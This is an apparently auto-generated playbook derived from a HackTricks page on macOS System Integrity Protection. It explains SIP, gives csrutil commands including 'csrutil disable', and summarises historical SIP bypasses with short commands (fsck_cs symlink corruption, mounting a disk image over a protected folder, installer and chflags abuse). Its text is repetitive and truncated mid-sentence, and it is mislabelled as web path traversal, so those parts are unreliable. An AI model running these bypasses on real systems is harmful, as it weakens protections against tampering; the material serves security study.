# macOS SIP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-724D3E029951827A`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sip.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sip.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

It was discovered that it was possible to swap the installer package after the system verified its code signature and then, the system would install the malicious package instead of the original. As these actions were performed by system_installd, it would allow to bypass SIP.

## Concept

In CVE-2022-22583 it was discovered that the same system_installd process could still be abused because it was putting the post-install script inside a random named folder protected by SIP inside /tmp. The thing is that /tmp itself isn't protected by SIP, so it was possible to mount a virtual image on it, then the installer would put in there the post-install script, unmount the virtual image, recreate all the folders and add the post installation script with the payload to execute.

## Objective

It was discovered that it was possible to swap the installer package after the system verified its code signature and then, the system would install the malicious package instead of the original. As these actions were performed by system_installd, it would allow to bypass SIP.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Basic Information** (command 2)
- Basic Information** (command 3)
- SIP Status

## Tools

file

## Phases

### analysis: **Basic Information**

System Integrity Protection (SIP) in macOS is a mechanism designed to prevent even the most privileged users from making unauthorized changes to key system folders. This feature plays a crucial role in maintaining the integrity of the system by restricting actions like adding, modifying, or deleting files in protected areas. The primary folders shielded by SIP include: /System /bin /sbin /usr The rules that govern SIP's behavior are defined in the configuration file located at /System/Library/Sa

```javascript
/usr
* /usr/libexec/cups
* /usr/local
* /usr/share/man
```

### analysis: **Basic Information** (command 2)

System Integrity Protection (SIP) in macOS is a mechanism designed to prevent even the most privileged users from making unauthorized changes to key system folders. This feature plays a crucial role in maintaining the integrity of the system by restricting actions like adding, modifying, or deleting files in protected areas. The primary folders shielded by SIP include: /System /bin /sbin /usr The rules that govern SIP's behavior are defined in the configuration file located at /System/Library/Sa

```bash
ls -lOd /usr/libexec/cups
drwxr-xr-x  11 root  wheel  sunlnk 352 May 13 00:29 /usr/libexec/cups
```

### analysis: **Basic Information** (command 3)

System Integrity Protection (SIP) in macOS is a mechanism designed to prevent even the most privileged users from making unauthorized changes to key system folders. This feature plays a crucial role in maintaining the integrity of the system by restricting actions like adding, modifying, or deleting files in protected areas. The primary folders shielded by SIP include: /System /bin /sbin /usr The rules that govern SIP's behavior are defined in the configuration file located at /System/Library/Sa

```bash
ls -lOd /usr/libexec
drwxr-xr-x  338 root  wheel  restricted 10816 May 13 00:29 /usr/libexec
```

### analysis: SIP Status

You can check if SIP is enabled on your system with the following command: If you need to disable SIP, you must restart your computer in recovery mode (by pressing Command+R during startup), then execute the following command: If you wish to keep SIP enabled but remove debugging protections, you can do so with:

```bash
csrutil status
```

### analysis: SIP Status (command 2)

You can check if SIP is enabled on your system with the following command: If you need to disable SIP, you must restart your computer in recovery mode (by pressing Command+R during startup), then execute the following command: If you wish to keep SIP enabled but remove debugging protections, you can do so with:

```bash
csrutil disable
```

### analysis: SIP Status (command 3)

You can check if SIP is enabled on your system with the following command: If you need to disable SIP, you must restart your computer in recovery mode (by pressing Command+R during startup), then execute the following command: If you wish to keep SIP enabled but remove debugging protections, you can do so with:

```bash
csrutil enable --without debug
```

### analysis: [fsck\_cs utility](https://www.theregister.com/2016/03/30/apple\_os\_x\_rootless/)

A vulnerability was identified where fsck_cs was misled into corrupting a crucial file, due to its ability to follow symbolic links. Specifically, attackers crafted a link from _/dev/diskX_ to the file /System/Library/Extensions/AppleKextExcludeList.kext/Contents/Info.plist. Executing fsck_cs on _/dev/diskX_ led to the corruption of Info.plist. This file's integrity is vital for the operating system's SIP (System Integrity Protection), which controls the loading of kernel extensions. Once corrup

```bash
ln -s /System/Library/Extensions/AppleKextExcludeList.kext/Contents/Info.plist /dev/diskX
fsck_cs /dev/diskX 1>&-
touch /Library/Extensions/
reboot
```

### recon: [Mount over SIP protected folders](https://www.slideshare.net/i0n1c/syscan360-stefan-esser-os-x-el-capitan-sinking-the-ship)

It was possible to mount a new file system over SIP protected folders to bypass the protection.

```bash
mkdir evil
# Add contento to the folder
hdiutil create -srcfolder evil evil.dmg
hdiutil attach -mountpoint /System/Library/Snadbox/ evil.dmg
```

### exploitation: [Upgrader bypass (2016)](https://objective-see.org/blog/blog\_0x14.html)

The system is set to boot from an embedded installer disk image within the Install macOS Sierra.app to upgrade the OS, utilizing the bless utility. The command used is as follows: The security of this process can be compromised if an attacker alters the upgrade image (InstallESD.dmg) before booting. The strategy involves substituting a dynamic loader (dyld) with a malicious version (libBaseIA.dylib). This replacement results in the execution of the attacker's code when the installer is initiated

```bash
/usr/sbin/bless -setBoot -folder /Volumes/Macintosh HD/macOS Install Data -bootefi /Volumes/Macintosh HD/macOS Install Data/boot.efi -options config="\macOS Install Data\com.apple.Boot" -label macOS Installer
```

### analysis: CVE-2023-42860

As detailed in this blog post, a postinstall script from InstallAssistant.pkg packages allowed was executing: and it was possible to crate a symlink in ${SHARED_SUPPORT_PATH}/SharedSupport.dmg that would allow a user to unrestrict any file, bypassing SIP protection.

```bash
/usr/bin/chflags -h norestricted "${SHARED_SUPPORT_PATH}/SharedSupport.dmg"
```

### analysis: Check Snapshots

The command diskutil apfs list lists the details of the APFS volumes and their layout: Container disk3 966B902E-EDBA-4775-B743-CF97A0556A13 APFS Volume Disk (Role): disk3s1 (System) Name: Macintosh HD (Case-insensitive) Mount Point: /System/Volumes/Update/mnt1 Capacity Consumed: 12819210240 B (12.8 GB) Snapshot Mount Point: / Snapshot Sealed: Yes [...] Volume disk3s5 281959B7-07A1-4940-BDDF-6419360F3327 Mount Point: /System/Volumes/Data Capacity Consumed: 412071784448 B (412.1 GB) Sealed: No In

```bash
csrutil authenticated-root status
Authenticated Root status: enabled
```

**Expected:** output it's possible to see that user-accessible locations are mounted under /System/Volumes/Data.

### analysis: Check Snapshots (command 2)

The command diskutil apfs list lists the details of the APFS volumes and their layout: Container disk3 966B902E-EDBA-4775-B743-CF97A0556A13 APFS Volume Disk (Role): disk3s1 (System) Name: Macintosh HD (Case-insensitive) Mount Point: /System/Volumes/Update/mnt1 Capacity Consumed: 12819210240 B (12.8 GB) Snapshot Mount Point: / Snapshot Sealed: Yes [...] Volume disk3s5 281959B7-07A1-4940-BDDF-6419360F3327 Mount Point: /System/Volumes/Data Capacity Consumed: 412071784448 B (412.1 GB) Sealed: No In

```bash
mount
/dev/disk3s1s1 on / (apfs, sealed, local, read-only, journaled)
```

**Expected:** output it's possible to see that user-accessible locations are mounted under /System/Volumes/Data.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sip.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-sip.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
